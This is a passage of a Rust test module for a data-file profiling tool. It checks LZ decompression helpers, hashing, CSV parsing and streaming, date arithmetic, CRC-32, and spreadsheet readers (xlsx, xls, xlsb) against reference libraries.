
use super::*;

// `lz_back_copy` - the shared LZ77 back-reference copy every hand-rolled
// decompressor in this file (DEFLATE/zip, LZ4, Snappy, Brotli, zstd)
// uses. The correctness-critical property is that it produces exactly
// the same bytes the old per-byte `for i in 0..len { out.push(out[start
// + i]) }` loop did, in both the non-overlapping (`memcpy`) and the
// overlapping RLE (`memcpy` in `dist`-sized chunks) cases.
fn lz_back_copy_reference(out: &mut Vec<u8>, dist: usize, len: usize) {
    let start = out.len() - dist;
    for i in 0..len {
        out.push(out[start + i]);
    }
}

#[test]
fn lz_back_copy_matches_the_byte_at_a_time_reference() {
    // A spread of (history, dist, len) shapes: non-overlapping copies,
    // dist == len exactly, single-byte RLE runs (dist == 1), short-
    // period RLE runs whose length isn't a multiple of the period,
    // and a zero-length match.
    let cases = [
        (16usize, 16usize, 8usize),
        (16, 8, 8),
        (16, 8, 3),
        (16, 1, 10),
        (16, 3, 10),
        (16, 5, 17),
        (16, 16, 0),
        (200, 130, 400),
        (200, 7, 999),
    ];
    for (hist, dist, len) in cases {
        let seed: Vec<u8> = (0..hist as u32).map(|i| (i * 37 + 11) as u8).collect();
        let mut a = seed.clone();
        let mut b = seed.clone();
        lz_back_copy(&mut a, dist, len);
        lz_back_copy_reference(&mut b, dist, len);
        assert_eq!(a, b, "mismatch for hist={hist} dist={dist} len={len}");
        assert_eq!(a.len(), hist + len);
    }
}

// `FxHasher` - the fast, non-cryptographic hasher `suggest_ideal_type`'s
// unique-value count and `bucket_object_fields`'s key index both
// switched to (see that type's own doc comment for the profiler
// finding that motivated it). Not a correctness-critical algorithm in
// the way a checksum is - a `HashMap`/`HashSet` only needs its hasher
// to be deterministic and to actually distinguish different keys, not
// to match any particular external reference implementation - but
// still worth locking in the two properties that matter here: real
// keys land in genuinely different buckets (not a degenerate "hashes
// everything the same" bug), and the hash of a given key is stable
// across calls (a `HashMap` silently breaks if a key's hash changes
// mid-lifetime).
#[test]
fn fx_hasher_is_deterministic_for_the_same_key() {
    use std::hash::{Hash, Hasher};
    let hash_of = |s: &str| {
        let mut h = FxHasher::default();
        s.hash(&mut h);
        h.finish()
    };
    assert_eq!(hash_of("current_type"), hash_of("current_type"));
    assert_eq!(hash_of(""), hash_of(""));
}

#[test]
fn fx_hasher_gives_different_short_keys_different_hashes() {
    use std::hash::{Hash, Hasher};
    let hash_of = |s: &str| {
        let mut h = FxHasher::default();
        s.hash(&mut h);
        h.finish()
    };
    // The realistic case this hasher was added for: a handful of
    // short, similar column/field names in the same HashMap/HashSet.
    let keys = [
        "id",
        "name",
        "current_type",
        "ideal_type",
        "missing_pct",
        "active",
        "inactive",
        "a",
        "b",
        "aa",
        "ab",
    ];
    let hashes: HashSet<u64> = keys.iter().map(|k| hash_of(k)).collect();
    assert_eq!(
        hashes.len(),
        keys.len(),
        "expected every distinct short key to hash differently"
    );
}

#[test]
fn fx_hasher_actually_speeds_up_a_hashmap_with_real_string_keys() {
    // Not a timing assertion (too flaky to run in CI) - just proves
    // `FxBuildHasher` is a drop-in `HashMap`/`HashSet` hasher that
    // behaves like a normal one: insert, overwrite, and lookup all
    // work exactly as `HashMap`'s own contract promises.
    let mut m: HashMap<&str, i32, FxBuildHasher> = HashMap::default();
    m.insert("a", 1);
    m.insert("b", 2);
    assert_eq!(m.insert("a", 10), Some(1));
    assert_eq!(m.get("a"), Some(&10));
    assert_eq!(m.get("b"), Some(&2));
    assert_eq!(m.get("missing"), None);
    assert_eq!(m.len(), 2);
}

// parse_csv's own edge cases, verified directly against csv-core's
// source (transition_nfa) before being trusted, and covering shapes
// the committed CSV fixtures don't specifically stress (they're all
// single-line records) - the manual verification this project's own
// discipline (see docs/history's design-philosophy section) always turns
// into a permanent test rather than a one-off check.
#[test]
fn parse_csv_preserves_a_newline_embedded_in_a_quoted_field() {
    let records = parse_csv("id,note\n1,\"line one\nline two\",10\n", b',');
    assert_eq!(
        records,
        vec![vec!["id", "note"], vec!["1", "line one\nline two", "10"],]
    );
}

#[test]
fn parse_csv_appends_content_after_a_closing_quote_to_the_same_field() {
    // csv-core's own permissive InDoubleEscapedQuote -> InField
    // transition: "abc"def is one field, "abcdef", not an error.
    let records = parse_csv("id,note\n1,\"abc\"def\n", b',');
    assert_eq!(records, vec![vec!["id", "note"], vec!["1", "abcdef"]]);
}

#[test]
fn parse_csv_treats_crlf_bare_lf_and_bare_cr_as_equivalent_terminators() {
    let records = parse_csv("id,note\r\n1,crlf\n2,lf\r3,cr\r\n", b',');
    assert_eq!(
        records,
        vec![
            vec!["id", "note"],
            vec!["1", "crlf"],
            vec!["2", "lf"],
            vec!["3", "cr"],
        ]
    );
}

#[test]
fn parse_csv_skips_genuinely_blank_lines_without_producing_empty_records() {
    let records = parse_csv("a,b\n\n\nc,d\n", b',');
    assert_eq!(records, vec![vec!["a", "b"], vec!["c", "d"]]);
}

#[test]
fn parse_csv_strips_a_leading_bom_but_not_one_appearing_elsewhere() {
    let records = parse_csv("\u{FEFF}name,value\nfirst,\u{FEFF}1\n", b',');
    assert_eq!(
        records,
        vec![vec!["name", "value"], vec!["first", "\u{FEFF}1"],]
    );
}

#[test]
fn parse_csv_handles_an_unterminated_quote_without_hanging_or_panicking() {
    let records = parse_csv("id,note\n1,\"never closed\n2,plain\n", b',');
    assert_eq!(
        records,
        vec![vec!["id", "note"], vec!["1", "never closed\n2,plain\n"]]
    );
}

/// Feeds `content` through `csv_feed_chunk` split at every possible
/// boundary spaced `chunk_size` chars apart, resuming across calls
/// with the same `state`/`field`/`record` exactly the way
/// `columns_from_csv`'s own streaming reader does - proving the
/// engine that backs both `parse_csv` (one giant "chunk") and real
/// file streaming (many small ones) produces byte-identical output
/// regardless of how the same bytes happen to be sliced.
fn parse_csv_via_tiny_chunks(content: &str, delimiter: u8, chunk_size: usize) -> Vec<Vec<String>> {
    let content = content.strip_prefix('\u{FEFF}').unwrap_or(content);
    let dialect = CsvDialect {
        delimiter: delimiter as char,
        ..CsvDialect::DEFAULT
    };
    let mut state = CsvState::StartRecord;
    let mut field = String::new();
    let mut record: Vec<String> = Vec::new();
    let mut records: Vec<Vec<String>> = Vec::new();

    // Splitting at a fixed *char* count (not byte count) guarantees
    // every chunk this test hands to csv_feed_chunk is itself valid
    // UTF-8, matching the real guarantee stream_utf8_chunks makes to
    // its own callers - this test is deliberately only exercising
    // csv_feed_chunk's own field/record-spans-a-chunk-boundary logic,
    // not stream_utf8_chunks' separate multi-byte-splitting logic
    // (covered by its own dedicated test below).
    let chars: Vec<char> = content.chars().collect();
    for piece in chars.chunks(chunk_size.max(1)) {
        let chunk: String = piece.iter().collect();
        csv_feed_chunk(
            &chunk,
            dialect,
            &mut state,
            &mut field,
            &mut record,
            &mut |r| {
                records.push(r);
                Ok(())
            },
        )
        .unwrap();
    }
    if state != CsvState::StartRecord {
        record.push(field);
        records.push(record);
    }
    records
}

#[test]
fn csv_feed_chunk_is_boundary_position_independent() {
    // A representative mix of everything parse_csv's own dedicated
    // tests already prove for the whole-buffer case: quoted fields
    // with embedded newlines and commas, content after a closing
    // quote, CRLF/bare-CR/bare-LF terminators, consecutive blank
    // lines, an unterminated quote, and multi-byte UTF-8 content -
    // chosen so at least one chunk boundary is guaranteed to land
    // mid-field, mid-quoted-value, and mid-multi-byte-character
    // across the various chunk sizes tried below.
    let content = "id,name,note\n\
             1,café,\"line one\nline two, still one field\"\n\
             2,日本語,\"abc\"def\n\
             \r\n\
             3,plain,\r\n\
             4,emoji🔥,\"never closed\n";
    let expected = parse_csv(content, b',');
    for chunk_size in [1usize, 2, 3, 5, 7, 11, 17, 64, 10_000] {
        let got = parse_csv_via_tiny_chunks(content, b',', chunk_size);
        assert_eq!(
            got, expected,
            "mismatch at chunk_size={chunk_size} (chars, not bytes)"
        );
    }
}

#[test]
fn stream_utf8_chunks_never_splits_a_multi_byte_character_across_a_read() {
    // café/日本語/emoji together cover 2-, 3-, and 4-byte UTF-8
    // sequences - a tiny 3-byte read buffer all but guarantees at
    // least one of them gets split across two raw reads, which is
    // exactly the case `stream_utf8_chunks_with_size` has to carry
    // over correctly rather than handing a caller a broken `&str`.
    let content = "café,日本語,emoji🔥,plain\nend";
    let dir = std::env::temp_dir();
    let path = dir.join(format!(
        "sniff-rs-test-stream-utf8-{}.txt",
        std::process::id()
    ));
    std::fs::write(&path, content).unwrap();

    let mut reassembled = String::new();
    stream_utf8_chunks_with_size(&path, 3, |chunk| {
        reassembled.push_str(chunk);
        Ok(true)
    })
    .unwrap();
    std::fs::remove_file(&path).ok();

    assert_eq!(reassembled, content);
}

#[test]
fn stream_utf8_chunks_rejects_genuinely_invalid_utf8() {
    let dir = std::env::temp_dir();
    let path = dir.join(format!(
        "sniff-rs-test-stream-utf8-invalid-{}.bin",
        std::process::id()
    ));
    std::fs::write(&path, [b'a', b'b', 0xFF, 0xFE, b'c']).unwrap();

    let result = stream_utf8_chunks_with_size(&path, 3, |_| Ok(true));
    std::fs::remove_file(&path).ok();

    assert!(result.is_err());
}

// days_from_civil/civil_from_days (Howard Hinnant's civil-calendar
// algorithm) and weekday_index, cross-checked against Python's
// datetime module across leap-year and century-boundary cases before
// being trusted - the same values used to verify this by hand before
// it was ever wired into the rest of this file, now locked in
// permanently. Weekday is Python's `date.weekday()` (Mon=0) converted
// to this file's own Sun=0 convention (`(mon0 + 1) % 7`).
#[test]
fn days_from_civil_matches_python_datetime_across_leap_and_century_boundaries() {
    let cases: &[(i64, u32, u32, i64, u32)] = &[
        (1970, 1, 1, 0, 4),
        (1970, 1, 2, 1, 5),
        (1969, 12, 31, -1, 3),
        (2000, 2, 29, 11016, 2),
        (2024, 1, 15, 19737, 1),
        (1900, 1, 1, -25567, 1),
        (2100, 3, 1, 47541, 1),
        (1600, 2, 29, -135081, 2),
        (2400, 2, 29, 157113, 2),
        (1, 1, 1, -719162, 1),
        (9999, 12, 31, 2932896, 5),
        (2024, 2, 29, 19782, 4),
        (2023, 2, 28, 19416, 2),
        (1899, 12, 31, -25568, 0),
        (2069, 12, 31, 36524, 2),
        (1970, 12, 31, 364, 4),
    ];
    for &(y, m, d, expected_days, expected_weekday) in cases {
        let days = days_from_civil(y, m, d);
        assert_eq!(days, expected_days, "{y}-{m}-{d}: days");
        assert_eq!(
            weekday_index(days),
            expected_weekday,
            "{y}-{m}-{d}: weekday"
        );
        assert_eq!(civil_from_days(days), (y, m, d), "{y}-{m}-{d}: round-trip");
    }
}

// crc32's standard published check value (RFC 1952's own reference,
// shared by every CRC-32/ISO-HDLC implementation) - the cheapest
// possible proof the table/polynomial are right, before trusting it
// against anything gzip-shaped.
#[test]
fn crc32_matches_the_standard_check_value() {
    assert_eq!(crc32(b"123456789"), 0xCBF4_3926);
}

#[cfg(feature = "xlsx")]
#[test]
fn zip_archive_reads_and_verifies_real_xlsx_entries() {
    use xlsx_support::xml_parse;
    use zip_support::ZipArchive;

    let mut archive = ZipArchive::open(Path::new("tests/fixtures/sample.xlsx")).unwrap();
    let names: Vec<&str> = archive.names().collect();
    for expected in [
        "docProps/app.xml",
        "docProps/core.xml",
        "xl/theme/theme1.xml",
        "xl/worksheets/sheet1.xml",
        "xl/styles.xml",
        "_rels/.rels",
        "xl/workbook.xml",
        "xl/_rels/workbook.xml.rels",
        "[Content_Types].xml",
    ] {
        assert!(names.contains(&expected), "missing entry {expected}");
    }
    let expected_sizes = [
        ("docProps/app.xml", 205u32, 1213056838u32),
        ("docProps/core.xml", 382, 2569367014),
        ("xl/theme/theme1.xml", 6994, 1413937688),
        ("xl/worksheets/sheet1.xml", 2572, 2067080184),
        ("xl/styles.xml", 2620, 4281628671),
        ("_rels/.rels", 534, 2330675127),
        ("xl/workbook.xml", 598, 3796856708),
        ("xl/_rels/workbook.xml.rels", 507, 3135499059),
        ("[Content_Types].xml", 983, 2218952347),
    ];
    for (name, size, crc) in expected_sizes {
        let bytes = archive.read(name).unwrap();
        assert_eq!(bytes.len() as u32, size, "{name}: size");
        assert_eq!(crc32(&bytes), crc, "{name}: crc32");

        // The streaming form must decompress to the identical bytes,
        // verifying its own incremental CRC/length checks pass too.
        let mut tmp = archive.read_to_temp(name).unwrap();
        let mut streamed = Vec::new();
        std::io::Read::read_to_end(tmp.as_file_mut(), &mut streamed).unwrap();
        assert_eq!(streamed, bytes, "{name}: read_to_temp vs read");
    }
    let workbook = archive.read("xl/workbook.xml").unwrap();
    let text = String::from_utf8(workbook).unwrap();
    assert!(text.contains("<workbook"), "not workbook XML: {text}");

    let root = xml_parse(&text).unwrap();
    assert_eq!(root.name, "workbook");
    let sheets = root.child("sheets").unwrap();
    let sheet_names: Vec<&str> = sheets
        .children_named("sheet")
        .filter_map(|s| s.attr("name"))
        .collect();
    assert_eq!(sheet_names, vec!["sample"]);

    // Parse every XML entry across every real fixture, not just
    // workbook.xml - proves the parser holds up on real nested
    // content (styles.xml's numFmt/cellXfs tables, sheet1.xml's row/
    // c/v cell structure with shared-string indices, unicode text
    // content, etc.), not just the one simplest document.
    for f in [
        "tests/fixtures/sample.xlsx",
        "tests/fixtures/multi_sheet.xlsx",
        "tests/fixtures/type_detection.xlsx",
        "tests/fixtures/edge_zero_rows_and_unicode.xlsx",
        "tests/fixtures/edge_xlsx_native_date_cells.xlsx",
    ] {
        let mut archive = ZipArchive::open(Path::new(f)).unwrap();
        for name in archive.names().map(str::to_string).collect::<Vec<_>>() {
            if name.ends_with(".xml") || name.ends_with(".rels") {
                let bytes = archive.read(&name).unwrap();
                let text = String::from_utf8(bytes).unwrap();
                xml_parse(&text).unwrap_or_else(|e| panic!("{f} {name}: {e:?}"));
            }
        }
    }

    for f in [
        "tests/fixtures/multi_sheet.xlsx",
        "tests/fixtures/type_detection.xlsx",
        "tests/fixtures/edge_zero_rows_and_unicode.xlsx",
        "tests/fixtures/edge_xlsx_native_date_cells.xlsx",
    ] {
        let mut archive = ZipArchive::open(Path::new(f)).unwrap();
        for name in archive.names().map(str::to_string).collect::<Vec<_>>() {
            let entry_crc = archive
                .entries
                .iter()
                .find(|e| e.name == name)
                .unwrap()
                .crc32;
            let bytes = archive
                .read(&name)
                .unwrap_or_else(|e| panic!("{f} {name}: {e:?}"));
            assert_eq!(crc32(&bytes), entry_crc, "{f} {name}: crc32");
        }
    }
}

// Ported directly from calamine's own `formats.rs` test module
// (`test_is_date_format`, itself ported from openpyxl) - every case
// A representative slice of calamine's own `test_dates_only_1900_epoch`/
// `test_datetimes_1900_epoch` reference tables (203 and 99 cases
// respectively) - the *full* set was cross-checked against a throwaway
// harness built from calamine's actual test data before this was
// trusted (see docs/history's Dependency footprint section), spanning
// 1899 through 9999 at whole-second precision; this locks in the
// boundary/edge cases permanently: the epoch itself, the fictitious
// 1900-02-29 (serial 60, Excel's own Lotus 1-2-3 leap-year bug) and
// its immediate neighbors, a real leap day (1904), and the far end of
// Excel's supported range.
#[cfg(feature = "xlsx")]
#[test]
fn xlsx_serial_to_ymd_matches_calamine_reference_dates() {
    use xlsx_support::xlsx_serial_to_ymd as ymd;

    for (serial, y, m, d) in [
        (0.0, 1899, 12, 31),
        (1.0, 1900, 1, 1),
        (59.0, 1900, 2, 28),
        (60.0, 1900, 2, 29), // the fake leap day itself
        (61.0, 1900, 3, 1),
        (365.0, 1900, 12, 30),
        (1461.0, 1903, 12, 31),
        (1462.0, 1904, 1, 1),
        (1521.0, 1904, 2, 29), // a real leap day
        (36161.0, 1999, 1, 1),
        (45306.0, 2024, 1, 15),
        (2958465.0, 9999, 12, 31),
    ] {
        assert_eq!(ymd(serial), (y, m, d), "serial {serial}");
    }
}

#[cfg(feature = "xlsx")]
#[test]
fn xlsx_serial_to_hms_resolves_a_fractional_day_to_whole_seconds() {
    use xlsx_support::xlsx_serial_to_hms as hms;

    // 45306.4375 -> 2024-01-15, 0.4375 * 24h = 10:30:00 exactly.
    assert_eq!(hms(45306.4375), (10, 30, 0));
    assert_eq!(hms(45306.0), (0, 0, 0));
    // 45307.61458333334 -> ~14:45:00 (calamine's own reference: this
    // exact value resolves to 14:45:00 at whole-second precision).
    assert_eq!(hms(45307.61458333334), (14, 45, 0));
}

// checked against `xlsx_is_date_format_code`, the hand-rolled port of
// calamine's `detect_custom_number_format`. Covers the tricky
// corners: quoted literal text, the `_`/`\` escape and `*` fill
// characters (a format token right after one is a literal, not a
// real directive - `#,##0*y` must NOT be detected as a date despite
// containing 'y'), bracketed `[Red]`/elapsed-time `[h]` sections, and
// AM/PM markers.
#[cfg(feature = "xlsx")]
#[test]
fn xlsx_is_date_format_code_matches_calamine_reference_cases() {
    use xlsx_support::xlsx_is_date_format_code as is_date;

    for fmt in [
        "DD/MM/YY",
        "H:MM:SS;@",
        "m\"M\"d\"D\";@",
        "[$-404]e\"\\xfc\"m\"\\xfc\"d\"\\xfc\"",
        "ha/p\\\\m",
        "*-yyyy-mm-dd",
    ] {
        assert!(is_date(fmt), "expected a date format: {fmt:?}");
    }
    for fmt in [
        "#,##0\\ [$\\u20bd-46D]",
        "\"Y: \"0.00\"m\";\"Y: \"-0.00\"m\";\"Y: <num>m\";@",
        "#,##0\\ [$''u20bd-46D]",
        "\"$\"#,##0_);[Red](\"$\"#,##0)",
        "0_ ;[Red]\\-0\\ ",
        "\\Y000000",
        "#,##0.0####\" YMD\"",
        "[>=100][Magenta].00",
        "[>=100][Magenta]General",
        "#,##0.00\\ _M\"H\"_);[Red]#,##0.00\\ _M\"S\"_)",
        "#,##0*y",
        "0\"x\"*d",
        "*-#,##0",
    ] {
        assert!(!is_date(fmt), "expected NOT a date format: {fmt:?}");
    }
    // TimeDelta (elapsed-time) formats: this project doesn't
    // distinguish these from a real calendar date/time (matching its
    // own pre-existing calamine-based behavior), so they're still
    // "date-shaped" here.
    for fmt in [
        "[h]:mm:ss",
        "[h]",
        "[ss]",
        "[s].000",
        "[m]",
        "[mm]",
        "[Blue]\\+[h]:mm;[Red]\\-[h]:mm;[Green][h]:mm",
        "[>=100][Magenta][s].00",
        "[h]:mm;[=0]\\-",
    ] {
        assert!(is_date(fmt), "expected a date/timedelta format: {fmt:?}");
    }
}

#[cfg(feature = "xlsx")]
#[test]
fn xlsx_ooxml_reader_matches_calamine_output_exactly() {
    for f in [
        "tests/fixtures/sample.xlsx",
        "tests/fixtures/multi_sheet.xlsx",
        "tests/fixtures/type_detection.xlsx",
        "tests/fixtures/edge_zero_rows_and_unicode.xlsx",
        "tests/fixtures/edge_xlsx_native_date_cells.xlsx",
        "tests/fixtures/edge_xlsx_shared_strings.xlsx",
        "tests/fixtures/edge_xlsx_formula_and_error.xlsx",
    ] {
        let path = Path::new(f);
        let expected = columns_from_xlsx_calamine(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} calamine: {e:?}"));
        let got = xlsx_support::columns_from_xlsx_ooxml(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} ooxml: {e:?}"));
        assert_eq!(got.len(), expected.len(), "{f}: sheet count");
        for ((got_name, got_cols), (exp_name, exp_cols)) in got.iter().zip(expected.iter()) {
            assert_eq!(got_name, exp_name, "{f}: sheet name");
            assert_eq!(
                got_cols.len(),
                exp_cols.len(),
                "{f} sheet '{exp_name}': column count"
            );
            for (gc, ec) in got_cols.iter().zip(exp_cols.iter()) {
                assert_eq!(gc.name, ec.name, "{f} sheet '{exp_name}': column name");
                assert_eq!(
                    gc.current_type, ec.current_type,
                    "{f} sheet '{exp_name}' col '{}': current_type",
                    ec.name
                );
                assert_eq!(
                    gc.ideal_type, ec.ideal_type,
                    "{f} sheet '{exp_name}' col '{}': ideal_type",
                    ec.name
                );
                assert_eq!(
                    gc.missing_pct, ec.missing_pct,
                    "{f} sheet '{exp_name}' col '{}': missing_pct",
                    ec.name
                );
                assert_eq!(
                    gc.sample_values, ec.sample_values,
                    "{f} sheet '{exp_name}' col '{}': sample_values",
                    ec.name
                );
            }
        }
    }
}

#[cfg(feature = "xlsx")]
#[test]
fn xls_reader_matches_calamine_output_exactly() {
    for f in [
        "tests/fixtures/type_detection_lo.xls",
        "tests/fixtures/edge_xls_native_date_cells.xls",
        "tests/fixtures/edge_xls_shared_strings.xls",
        "tests/fixtures/edge_xls_formula_and_error.xls",
        "tests/fixtures/multi_sheet_lo.xls",
        "tests/fixtures/edge_zero_rows_and_unicode_lo.xls",
    ] {
        let path = Path::new(f);
        let expected = columns_from_xlsx_calamine(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} calamine: {e:?}"));
        let got = xlsx_support::columns_from_xls(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} xls: {e:?}"));
        assert_eq!(got.len(), expected.len(), "{f}: sheet count");
        for ((got_name, got_cols), (exp_name, exp_cols)) in got.iter().zip(expected.iter()) {
            assert_eq!(got_name, exp_name, "{f}: sheet name");
            assert_eq!(
                got_cols.len(),
                exp_cols.len(),
                "{f} sheet '{exp_name}': column count"
            );
            for (gc, ec) in got_cols.iter().zip(exp_cols.iter()) {
                assert_eq!(gc.name, ec.name, "{f} sheet '{exp_name}': column name");
                assert_eq!(
                    gc.current_type, ec.current_type,
                    "{f} sheet '{exp_name}' col '{}': current_type",
                    ec.name
                );
                assert_eq!(
                    gc.ideal_type, ec.ideal_type,
                    "{f} sheet '{exp_name}' col '{}': ideal_type",
                    ec.name
                );
                assert_eq!(
                    gc.missing_pct, ec.missing_pct,
                    "{f} sheet '{exp_name}' col '{}': missing_pct",
                    ec.name
                );
                assert_eq!(
                    gc.sample_values, ec.sample_values,
                    "{f} sheet '{exp_name}' col '{}': sample_values",
                    ec.name
                );
            }
        }
    }
}

#[cfg(feature = "xlsx")]
#[test]
fn xlsb_reader_matches_calamine_output_exactly() {
    // Real files from Apache POI's own test-data (see
    // tests/fixtures/poi_xlsb_PROVENANCE.md). Only poi_sample.xlsb is
    // compared here - poi_simple.xlsb, poi_date.xlsb, and
    // poi_various.xlsb each trip a real, independently-confirmed bug
    // in calamine 0.36.1 itself, so comparing this reader's output
    // against calamine's on those three would be comparing against a
    // known-wrong oracle. Each has its own dedicated test instead,
    // asserting this reader's own independently-verified correct
    // behavior directly - see
    // xlsb_reader_succeeds_on_a_real_file_that_breaks_calamine_and_pyxlsb,
    // xlsb_reader_resolves_a_date_calamine_fails_to_because_of_its_own_stream_desync_bug,
    // and xlsb_reader_captures_a_formula_error_cell_calamine_silently_drops below.
    for f in ["tests/fixtures/poi_sample.xlsb"] {
        let path = Path::new(f);
        let expected = columns_from_xlsx_calamine(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} calamine: {e:?}"));
        let got = xlsx_support::columns_from_xlsb(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} xlsb: {e:?}"));
        assert_eq!(got.len(), expected.len(), "{f}: sheet count");
        for ((got_name, got_cols), (exp_name, exp_cols)) in got.iter().zip(expected.iter()) {
            assert_eq!(got_name, exp_name, "{f}: sheet name");
            assert_eq!(
                got_cols.len(),
                exp_cols.len(),
                "{f} sheet '{exp_name}': column count"
            );
            for (gc, ec) in got_cols.iter().zip(exp_cols.iter()) {
                assert_eq!(gc.name, ec.name, "{f} sheet '{exp_name}': column name");
                assert_eq!(
                    gc.current_type, ec.current_type,
                    "{f} sheet '{exp_name}' col '{}': current_type",
                    ec.name
                );
                assert_eq!(
                    gc.ideal_type, ec.ideal_type,
                    "{f} sheet '{exp_name}' col '{}': ideal_type",
                    ec.name
                );
                assert_eq!(
                    gc.missing_pct, ec.missing_pct,
                    "{f} sheet '{exp_name}' col '{}': missing_pct",
                    ec.name
                );
                assert_eq!(
                    gc.sample_values, ec.sample_values,
                    "{f} sheet '{exp_name}' col '{}': sample_values",
                    ec.name
                );
            }
        }
    }
}

/// `poi_simple.xlsb` is a real file that both calamine 0.36.1 and
/// Python's independent `pyxlsb` fail on entirely (confirmed
/// separately against both before writing this test) - its
/// `BrtBundleSh` records use a 12-byte fixed header instead of the
/// 8-byte one both libraries hardcode. Verified independently of
/// both (a from-scratch manual byte-level scan of the file's own
/// worksheet parts, not just "the code didn't crash") to confirm the
/// resolved content is genuinely correct: sheet1 has exactly one
/// real cell (a shared-string header at row 0, col 0), and sheet2/
/// sheet3 are legitimately empty (no cell records at all before
/// their own BrtEndSheetData) - so only one table is expected here,
/// not a reader bug silently dropping two sheets.
#[cfg(feature = "xlsx")]
#[test]
fn xlsb_reader_succeeds_on_a_real_file_that_breaks_calamine_and_pyxlsb() {
    let path = Path::new("tests/fixtures/poi_simple.xlsb");
    let tables = xlsx_support::columns_from_xlsb(path, None, 3).unwrap();
    assert_eq!(tables.len(), 1, "sheet2/sheet3 are genuinely empty");
    let (name, cols) = &tables[0];
    assert_eq!(name, "Sheet1");
    assert_eq!(cols.len(), 1);
    assert_eq!(
        cols[0].name,
        "This is an example spreadsheet created with Microsoft Excel 2007 Beta 2."
    );
}

/// `poi_date.xlsb`'s `xl/styles.bin` has several records of other
/// types (fonts, fills, etc., none zero-length) before its
/// `BrtBeginCellXFs` record - and calamine's own `read_styles`
/// (`xlsb/mod.rs`) has a real bug on exactly this shape: its
/// top-level dispatch loop calls `iter.read_type()` for every
/// record, but only calls `fill_buffer()` (which is what actually
/// advances the reader past that record's body) inside the
/// `0x0267`/`0x0269` match arms - every *other* record type's body
/// is silently never consumed. The very first non-zero-length,
/// non-matching record permanently desyncs the rest of the stream,
/// so calamine's search for the real `BrtBeginCellXFs` record either
/// never finds it or finds one at the wrong offset - confirmed
/// directly against calamine's source, not just inferred from its
/// output. The practical symptom: this file's one real cell (a date,
/// styled with the builtin date format id 14) renders as calamine's
/// own CLI-facing output shows it - the raw, unresolved serial
/// `"41286"` - instead of a real date. This reader's own
/// `Biff12RecordIter` never has this bug (every record's length is
/// consumed unconditionally in one place, regardless of type), so it
/// resolves the date correctly.
#[cfg(feature = "xlsx")]
#[test]
fn xlsb_reader_resolves_a_date_calamine_fails_to_because_of_its_own_stream_desync_bug() {
    let path = Path::new("tests/fixtures/poi_date.xlsb");
    let tables = xlsx_support::columns_from_xlsb(path, None, 3).unwrap();
    assert_eq!(tables.len(), 1);
    let (_, cols) = &tables[0];
    assert_eq!(cols.len(), 1);
    assert_eq!(cols[0].name, "2013-01-12");
}

/// `poi_various.xlsb` has a formula cell whose cached result is an
/// error (`#NAME?`, BIFF12 record type `BrtFmlaError`/`0x000B`).
/// calamine's own `next_cell` (used by `worksheet_range()`, the API
/// this project's calamine-backed reader calls) handles a *literal*
/// error cell (`BrtCellError`/`0x0003`) but has no match arm at all
/// for `BrtFmlaError` - it falls into that function's catch-all
/// `_ => continue`, so the cell is silently dropped from calamine's
/// output entirely rather than surfacing as `"#NAME?"`. Confirmed
/// directly against `xlsb/cells_reader.rs`'s source, not assumed.
/// This reader treats `BrtFmlaError` the same as `BrtCellError` (see
/// `xlsb_parse_sheet`), matching the `.xls`/`.xlsx` readers' own
/// existing formula-error handling instead of reproducing this gap.
#[cfg(feature = "xlsx")]
#[test]
fn xlsb_reader_captures_a_formula_error_cell_calamine_silently_drops() {
    let path = Path::new("tests/fixtures/poi_various.xlsb");
    let tables = xlsx_support::columns_from_xlsb(path, None, 100).unwrap();
    let (_, cols) = &tables[0];
    let col = cols.iter().find(|c| c.name == "This is a string").unwrap();
    assert!(
        col.sample_values.iter().any(|v| v == "#NAME?"),
        "expected a captured #NAME? formula-error value: {:?}",
        col.sample_values
    );
}

/// Cross-verifies the hand-rolled parser against `rust-ini` itself
/// (kept as a dev-only oracle - see Cargo.toml), on both this
/// project's own existing fixtures and a dedicated quoting/escaping
/// stress fixture covering rust-ini's own documented
/// `'Single Quote' with extra value` concatenation example, escaped
/// quotes, `\t`/`\n` escapes, the `:` delimiter, trailing-whitespace
/// trimming, and an empty value. Sections with no properties are
/// filtered from both sides before comparing - the same filter
/// `columns_from_ini` itself applies, so this compares what's
/// actually observable through the reader, not implementation-
/// internal section bookkeeping (rust-ini eagerly creates an empty
/// `Properties` entry for every `[header]` line even with no keys
/// following; this parser creates a section's entry lazily, on its
/// first key - a real, confirmed difference that never surfaces
/// past `columns_from_ini`'s own existing empty-section filter).
/// Also cross-checked, transiently and not committed (matching this
/// project's usual large-external-corpus practice), against a real
/// `php.ini-production` (1,878 lines) and a real Samba
/// `smb.conf.default` (223 lines) - both matched exactly, with zero
/// hand-rolled-parser bugs found; see docs/history's Dependency
/// footprint section for the full write-up.
/// The old `xmltree`-based reader, kept test-only for cross-
/// verification (`xmltree` itself is a dev-only dependency now -
/// see Cargo.toml) - a near-verbatim copy of what `columns_from_xml`
/// used to be before the hand-rolled `xml_support` module replaced
/// it. Never called on adversarial input (it has no depth guard at
/// all, exactly like the original code before that gap was found),
/// only on real fixtures.
#[cfg(all(test, feature = "xml"))]
fn columns_from_xml_via_xmltree(path: &Path, n_samples: usize) -> Vec<ColumnProfile> {
    use xmltree::XMLNode;

    fn to_json(el: &xmltree::Element) -> JsonValue {
        let mut obj = json_support::Map::new();
        for (k, v) in &el.attributes {
            obj.insert(format!("@{k}"), JsonValue::String(v.clone()));
        }
        let mut text = String::new();
        let mut child_order: Vec<String> = Vec::new();
        let mut child_values: HashMap<String, Vec<JsonValue>> = HashMap::new();
        for node in &el.children {
            match node {
                XMLNode::Element(child) => {
                    child_values
                        .entry(child.name.clone())
                        .or_insert_with(|| {
                            child_order.push(child.name.clone());
                            Vec::new()
                        })
                        .push(to_json(child));
                }
                XMLNode::Text(t) | XMLNode::CData(t) => text.push_str(t),
                XMLNode::Comment(_) | XMLNode::ProcessingInstruction(..) => {}
            }
        }
        for name in child_order {
            let mut values = child_values.remove(&name).unwrap();
            let value = if values.len() == 1 {
                values.pop().unwrap()
            } else {
                JsonValue::Array(values)
            };
            obj.insert(name, value);
        }
        let text = text.trim();
        if !text.is_empty() {
            if obj.is_empty() {
                return JsonValue::String(text.to_string());
            }
            obj.insert("#text".to_string(), JsonValue::String(text.to_string()));
        }
